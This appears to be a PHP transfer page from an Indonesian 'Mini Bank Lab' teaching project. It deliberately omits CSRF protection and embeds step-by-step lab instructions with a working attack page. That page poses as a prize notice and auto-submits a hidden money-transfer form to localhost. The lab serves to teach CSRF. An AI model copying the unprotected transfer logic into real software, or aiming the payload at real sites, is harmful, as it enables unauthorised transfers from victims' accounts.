<?php
require 'config.php';
require_login();

// Ambil saldo
$stmt = $pdo->prepare("SELECT balance FROM users WHERE id = ?");
$stmt->execute([$_SESSION['user_id']]);
$balance = $stmt->fetchColumn();

$msg = '';
$msg_type = '';

if (isset($_POST['transfer'])) {
    $to = (int) $_POST['to_user_id'];
    $amount = (int) $_POST['amount'];
    
    // TIDAK ADA CSRF TOKEN → RENTAN
    if ($amount > 0 && $amount <= $balance) {
        try {
            $pdo->beginTransaction();
            
            $pdo->prepare("UPDATE users SET balance = balance - ? WHERE id = ?")
                ->execute([$amount, $_SESSION['user_id']]);
            
            $pdo->prepare("UPDATE users SET balance = balance + ? WHERE id = ?")
                ->execute([$amount, $to]);
            
            $pdo->prepare("INSERT INTO transfers (from_user_id, to_user_id, amount) VALUES (?,?,?)")
                ->execute([$_SESSION['user_id'], $to, $amount]);
            
            $pdo->commit();
            
            $msg = "Transfer berhasil! Rp " . number_format($amount, 0, ',', '.') . " telah dikirim.";
            $msg_type = 'success';
            
            // Update balance
            $stmt = $pdo->prepare("SELECT balance FROM users WHERE id = ?");
            $stmt->execute([$_SESSION['user_id']]);
            $balance = $stmt->fetchColumn();
            
        } catch (Exception $e) {
            $pdo->rollBack();
            $msg = "Transfer gagal: " . $e->getMessage();
            $msg_type = 'error';
        }
    } else {
        $msg = "Saldo tidak cukup atau nominal tidak valid!";
        $msg_type = 'error';
    }
}

// Get list of users for dropdown
$users = $pdo->query("SELECT id, name FROM users WHERE id != {$_SESSION['user_id']}")->fetchAll(PDO::FETCH_ASSOC);
?>
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Transfer (CSRF VUL) - Mini Bank Lab</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #1a237e 0%, #4a148c 100%);
            min-height: 100vh;
            padding: 20px;
        }
        
        .container {
            max-width: 900px;
            margin: 0 auto;
        }
        
        .back-btn {
            display: inline-block;
            color: white;
            text-decoration: none;
            padding: 10px 20px;
            background: rgba(255, 255, 255, 0.2);
            border-radius: 10px;
            margin-bottom: 20px;
            transition: all 0.3s ease;
        }
        
        .back-btn:hover {
            background: rgba(255, 255, 255, 0.3);
        }
        
        .main-card {
            background: rgba(255, 255, 255, 0.95);
            border-radius: 20px;
            padding: 40px;
            box-shadow: 0 20px 60px rgba(0, 0, 0, 0.3);
        }
        
        .header {
            text-align: center;
            margin-bottom: 30px;
        }
        
        .header h1 {
            background: linear-gradient(135deg, #ff4081 0%, #f50057 100%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
            font-size: 2em;
            margin-bottom: 10px;
        }
        
        .vulnerability-badge {
            display: inline-block;
            background: linear-gradient(135deg, #ff4081 0%, #f50057 100%);
            color: white;
            padding: 8px 20px;
            border-radius: 20px;
            font-weight: 600;
            font-size: 0.9em;
        }
        
        .balance-display {
            background: linear-gradient(135deg, #e91e63 0%, #9c27b0 100%);
            color: white;
            padding: 20px;
            border-radius: 15px;
            text-align: center;
            margin-bottom: 30px;
        }
        
        .balance-label {
            font-size: 0.9em;
            opacity: 0.9;
        }
        
        .balance-amount {
            font-size: 1.8em;
            font-weight: bold;
            margin-top: 5px;
        }
        
        .alert {
            padding: 15px 20px;
            border-radius: 10px;
            margin-bottom: 20px;
            font-weight: 500;
        }
        
        .alert-success {
            background: linear-gradient(135deg, #4caf50 0%, #45a049 100%);
            color: white;
        }
        
        .alert-error {
            background: linear-gradient(135deg, #ff4081 0%, #f50057 100%);
            color: white;
        }
        
        .form-group {
            margin-bottom: 25px;
        }
        
        label {
            display: block;
            color: #1a237e;
            font-weight: 600;
            margin-bottom: 8px;
        }
        
        select, input[type="number"] {
            width: 100%;
            padding: 15px;
            border: 2px solid #e1bee7;
            border-radius: 10px;
            font-size: 1em;
            transition: all 0.3s ease;
        }
        
        select:focus, input[type="number"]:focus {
            outline: none;
            border-color: #e91e63;
            box-shadow: 0 0 0 3px rgba(233, 30, 99, 0.1);
        }
        
        .btn-submit {
            width: 100%;
            padding: 15px;
            background: linear-gradient(135deg, #e91e63 0%, #9c27b0 100%);
            color: white;
            border: none;
            border-radius: 10px;
            font-size: 1.1em;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s ease;
        }
        
        .btn-submit:hover {
            transform: translateY(-2px);
            box-shadow: 0 10px 25px rgba(233, 30, 99, 0.4);
        }
        
        .instruction-box {
            background: linear-gradient(135deg, #fff3e0 0%, #ffe0e0 100%);
            border-left: 4px solid #ff4081;
            padding: 25px;
            border-radius: 10px;
            margin-top: 30px;
        }
        
        .instruction-box h3 {
            color: #d32f2f;
            margin-bottom: 15px;
            font-size: 1.2em;
        }
        
        .instruction-box ol {
            margin-left: 20px;
            color: #666;
            line-height: 1.8;
        }
        
        .instruction-box li {
            margin-bottom: 10px;
        }
        
        .code-box {
            background: #263238;
            color: #aed581;
            padding: 20px;
            border-radius: 10px;
            margin-top: 15px;
            overflow-x: auto;
            font-family: 'Courier New', monospace;
            font-size: 0.9em;
            line-height: 1.6;
        }
        
        .warning-box {
            background: linear-gradient(135deg, #ffebee 0%, #fce4ec 100%);
            border: 2px solid #ff4081;
            padding: 20px;
            border-radius: 10px;
            margin-bottom: 30px;
        }
        
        .warning-box h4 {
            color: #d32f2f;
            margin-bottom: 10px;
        }
        
        .warning-box p {
            color: #666;
            line-height: 1.6;
        }
        
        @media (max-width: 768px) {
            .main-card {
                padding: 25px;
            }
            
            .header h1 {
                font-size: 1.5em;
            }
            
            .balance-amount {
                font-size: 1.5em;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <a href="dashboard.php" class="back-btn">← Kembali ke Dashboard</a>
        
        <div class="main-card">
            <div class="header">
                <h1>⚠️ Transfer Uang (CSRF VULNERABLE)</h1>
                <span class="vulnerability-badge">🔓 TIDAK ADA PROTEKSI CSRF TOKEN</span>
            </div>
            
            <div class="warning-box">
                <h4>⚠️ PERHATIAN: Halaman Rentan CSRF!</h4>
                <p>
                    Halaman ini <strong>tidak memiliki proteksi CSRF token</strong>. 
                    Penyerang dapat membuat form di website lain yang secara otomatis 
                    mengirim request transfer ke halaman ini tanpa sepengetahuan user.
                </p>
            </div>
            
            <div class="balance-display">
                <div class="balance-label">💰 Saldo Anda Saat Ini:</div>
                <div class="balance-amount">Rp <?= number_format($balance, 0, ',', '.') ?></div>
            </div>
            
            <?php if ($msg): ?>
                <div class="alert alert-<?= $msg_type ?>">
                    <?= htmlspecialchars($msg) ?>
                </div>
            <?php endif; ?>
            
            <form method="POST">
                <div class="form-group">
                    <label for="to_user_id">👤 Transfer Ke:</label>
                    <select name="to_user_id" id="to_user_id" required>
                        <option value="">-- Pilih Penerima --</option>
                        <?php foreach ($users as $user): ?>
                            <option value="<?= $user['id'] ?>">
                                <?= htmlspecialchars($user['name']) ?> (ID: <?= $user['id'] ?>)
                            </option>
                        <?php endforeach; ?>
                    </select>
                </div>
                
                <div class="form-group">
                    <label for="amount">💵 Jumlah Transfer (Rp):</label>
                    <input type="number" name="amount" id="amount" 
                           placeholder="Masukkan nominal" 
                           min="1000" 
                           max="<?= $balance ?>" 
                           step="1000" 
                           required>
                </div>
                
                <button type="submit" name="transfer" class="btn-submit">
                    🚀 Kirim Transfer
                </button>
            </form>
            
            <div class="instruction-box">
                <h3>🎯 INSTRUKSI PRAKTIKUM SERANGAN CSRF</h3>
                <ol>
                    <li><strong>Login sebagai Alice</strong> di browser utama (Chrome/Edge)</li>
                    <li><strong>Buat file HTML serangan</strong> di Desktop dengan nama <code>attacker.html</code></li>
                    <li><strong>Copy kode berikut</strong> ke dalam file tersebut:</li>
                </ol>
                
                <div class="code-box">
&lt;!DOCTYPE html&gt;
&lt;html&gt;
&lt;head&gt;
    &lt;title&gt;You Won a Prize!&lt;/title&gt;
&lt;/head&gt;
&lt;body&gt;
    &lt;h1&gt;🎉 Congratulations! Click to claim your prize!&lt;/h1&gt;
    
    &lt;!-- Hidden malicious form --&gt;
    &lt;form id="csrf-form" 
          action="http://localhost/mini_bank/transfer_vul.php" 
          method="POST" 
          style="display:none;"&gt;
        &lt;input type="hidden" name="to_user_id" value="2"&gt;
        &lt;input type="hidden" name="amount" value="50000"&gt;
        &lt;input type="hidden" name="transfer" value="1"&gt;
    &lt;/form&gt;
    
    &lt;script&gt;
        // Auto-submit form saat halaman dibuka
        window.onload = function() {
            document.getElementById('csrf-form').submit();
        };
    &lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;
                </div>
                
                <ol start="4">
                    <li><strong>Buka file attacker.html</strong> dengan double-click (pastikan Alice masih login)</li>
                    <li><strong>Perhatikan</strong>: Transfer akan terjadi secara otomatis tanpa konfirmasi!</li>
                    <li><strong>Cek saldo Alice</strong> di dashboard - uang akan berkurang Rp 50.000</li>
                    <li><strong>Kesimpulan</strong>: Inilah bahaya CSRF! User tidak sadar uangnya ditransfer.</li>
                </ol>
            </div>
        </div>
    </div>
</body>
</html>